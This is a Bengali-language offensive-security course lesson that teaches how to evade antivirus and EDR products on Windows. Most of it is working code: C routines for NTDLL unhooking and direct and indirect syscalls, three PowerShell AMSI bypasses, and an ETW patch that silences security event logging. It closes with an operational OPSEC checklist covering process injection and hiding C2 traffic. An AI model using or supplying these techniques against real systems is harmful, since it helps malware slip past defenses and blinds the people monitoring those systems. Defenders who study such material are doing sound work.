# ক্লাস ১১: Advanced AV/EDR Bypass — Syscalls, Unhooking, AMSI Patch 🛡️

> **লেভেল:** God-Mode | **পূর্বশর্ত:** Windows API, Assembly, Malware Dev (class-09)

---

## 🎯 এই ক্লাসে যা শিখব

- EDR architecture ও hooking mechanisms
- NTDLL unhooking techniques
- Direct syscall ও indirect syscall
- AMSI bypass (multiple methods)
- ETW patching
- Reflective loading ও memory-only execution
- Cobalt Strike OPSEC best practices

---

## 🔍 EDR Architecture

```
Application
    ↓ API Call (e.g., VirtualAlloc)
NTDLL.dll (userland)
    ├── EDR Hook (JMP instruction → EDR DLL)
    │       ↓ inspects arguments
    │       ↓ policy decision
    └── Syscall (Ring 3 → Ring 0)
            ↓
        Kernel (ntoskrnl.exe)
            ├── Kernel callbacks (PsSetCreateProcessNotifyRoutine)
            ├── Minifilter drivers
            └── ETW (Event Tracing for Windows)
```

---

## 🪝 NTDLL Unhooking

```c
// Method 1: Fresh copy from disk
// EDR hook ntdll.dll in memory কিন্তু disk copy clean

#include <windows.h>
#include <stdio.h>

BOOL UnhookNTDLL() {
    // 1. Disk থেকে clean NTDLL পড়ুন
    HANDLE hFile = CreateFileW(
        L"C:\\Windows\\System32\\ntdll.dll",
        GENERIC_READ, FILE_SHARE_READ, NULL,
        OPEN_EXISTING, 0, NULL
    );

    HANDLE hMap = CreateFileMapping(hFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
    LPVOID freshNTDLL = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);

    // 2. Loaded NTDLL location খুঁজুন
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");

    // 3. .text section compare ও restore করুন
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hNtdll + dosHeader->e_lfanew);
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(ntHeaders);

    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++, section++) {
        if (strcmp((char*)section->Name, ".text") == 0) {
            DWORD oldProtect;

            // Write permission দিন
            VirtualProtect(
                (LPVOID)((BYTE*)hNtdll + section->VirtualAddress),
                section->Misc.VirtualSize,
                PAGE_EXECUTE_READWRITE, &oldProtect
            );

            // Fresh copy দিয়ে overwrite করুন
            memcpy(
                (LPVOID)((BYTE*)hNtdll + section->VirtualAddress),
                (LPVOID)((BYTE*)freshNTDLL + section->VirtualAddress),
                section->Misc.VirtualSize
            );

            // Permission restore করুন
            VirtualProtect(
                (LPVOID)((BYTE*)hNtdll + section->VirtualAddress),
                section->Misc.VirtualSize,
                oldProtect, &oldProtect
            );

            printf("[+] NTDLL .text section restored!\n");
            break;
        }
    }

    UnmapViewOfFile(freshNTDLL);
    CloseHandle(hMap);
    CloseHandle(hFile);
    return TRUE;
}
```

---

## ⚡ Direct Syscall

```c
// হুকের উপর দিয়ে সরাসরি kernel call করুন

// syscalls.asm (x64 MASM)
EXTERN g_NtAllocateVirtualMemorySyscallNum:DWORD

NtAllocateVirtualMemory PROC
    mov r10, rcx
    mov eax, [g_NtAllocateVirtualMemorySyscallNum]
    syscall
    ret
NtAllocateVirtualMemory ENDP

// C দিয়ে syscall number resolve করুন
DWORD ResolveSyscallNumber(LPCSTR funcName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    BYTE* pFunc = (BYTE*)GetProcAddress(hNtdll, funcName);

    // Unhook করা না হলে jump opcode check করুন
    if (pFunc[0] == 0xE9 || pFunc[0] == 0xFF) {
        // Hooked! Follow JMP to original
        // ...
    }

    // mov eax, <num> = 4C 8B D1 B8 ?? ?? 00 00
    for (int i = 0; i < 32; i++) {
        if (pFunc[i] == 0xB8) {  // mov eax
            return *(DWORD*)(pFunc + i + 1);
        }
    }
    return 0;
}
```

### Indirect Syscall (More Stealthy)

```c
// Direct syscall: call stack shows our code
// Indirect syscall: legitimate NTDLL থেকে syscall চালান

// ntdll.dll এ syscall instruction খুঁজুন
PVOID FindSyscallInstruction(LPCSTR funcName) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    BYTE* pFunc = (BYTE*)GetProcAddress(hNtdll, funcName);

    // "syscall; ret" pattern খুঁজুন
    for (int i = 0; i < 64; i++) {
        if (pFunc[i] == 0x0F && pFunc[i+1] == 0x05) {  // syscall opcode
            return pFunc + i;
        }
    }
    return NULL;
}

// asm function: syscall address-এ indirect jump
// mov rax, [syscall_addr]
// jmp rax   ; ntdll.dll থেকে syscall হবে
```

---

## 🛡️ AMSI Bypass

AMSI (Antimalware Scan Interface) — PowerShell/scripts scan করে।

```powershell
# Method 1: Patch amsi.dll in memory (classic)
# AmsiScanBuffer function-এr return value পরিবর্তন করুন

$Win32 = @"
using System;
using System.Runtime.InteropServices;
public class Win32 {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize,
        uint flNewProtect, out uint lpflOldProtect);
}
"@

Add-Type $Win32

$amsiDll  = [Win32]::LoadLibrary("amsi.dll")
$amsiScan = [Win32]::GetProcAddress($amsiDll, "AmsiScanBuffer")

$oldProt = 0
[Win32]::VirtualProtect($amsiScan, [UIntPtr]3, 0x40, [ref]$oldProt)

# ret instruction দিয়ে overwrite করুন (function immediately return)
$patch = [Byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
[System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $amsiScan, $patch.Length)

Write-Host "[+] AMSI Patched!"
```

```powershell
# Method 2: Context manipulation
# AmsiContext corrupt করুন

[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils') |
    ForEach-Object { $_.GetField('amsiInitFailed','NonPublic,Static') } |
    ForEach-Object { $_.SetValue($null, $true) }

# Method 3: Reflection + obfuscation
$a = [Ref].Assembly.GetTypes()
$b = $a | % {$_.GetFields('NonPublic,Static')}
$c = $b | ? {$_.Name -like '*Context*'}
$c.SetValue($null, [IntPtr]0x11)
```

---

## 📊 ETW Patching

ETW (Event Tracing for Windows) — security events log করে।

```c
// EtwEventWrite patch করুন → no events logged

BOOL PatchETW() {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    FARPROC pEtwEventWrite = GetProcAddress(hNtdll, "EtwEventWrite");

    DWORD oldProtect;
    VirtualProtect(pEtwEventWrite, 4, PAGE_EXECUTE_READWRITE, &oldProtect);

    // ret 14h → immediately return without logging
    BYTE patch[] = {0xC2, 0x14, 0x00};  // ret 0x14
    memcpy(pEtwEventWrite, patch, sizeof(patch));

    VirtualProtect(pEtwEventWrite, 4, oldProtect, &oldProtect);

    printf("[+] ETW patched! No more security events.\n");
    return TRUE;
}
```

---

## 🔧 Practical OPSEC Checklist

```
✅ NTDLL unhook করুন
✅ Direct/Indirect syscall ব্যবহার করুন
✅ AMSI bypass করুন
✅ ETW patch করুন
✅ Sleep obfuscation (encrypted memory during sleep)
✅ Call stack spoofing
✅ Stomped modules (clean DLL headers)
✅ Process injection: non-suspicious target process
✅ C2 traffic: legitimate domains/CDN use করুন
✅ Avoid: VirtualAllocEx + WriteProcessMemory combo
```

---

## 🛠️ Tools & Resources

| Tool/Resource      | ব্যবহার                           |
| ------------------ | --------------------------------- |
| **SysWhispers3**   | Syscall stub generator            |
| **Hell's Gate**    | Dynamic syscall number resolution |
| **Tartarus Gate**  | Unhooking technique               |
| **TitanLdr**       | Reflective loader                 |
| **matterpreter**   | AV evasion workshop               |
| **Maldev Academy** | Learning resource                 |

---

## ✅ চেকলিস্ট

- [ ] EDR hooking mechanism বুঝেছি
- [ ] NTDLL disk থেকে fresh copy করে unhook করেছি
- [ ] Direct syscall implement করেছি
- [ ] AMSI bypass করে EICAR test করেছি
- [ ] ETW patch করেছি
- [ ] AV/EDR detection rate কমাতে পেরেছি
- [ ] SysWhispers3 ব্যবহার করেছি
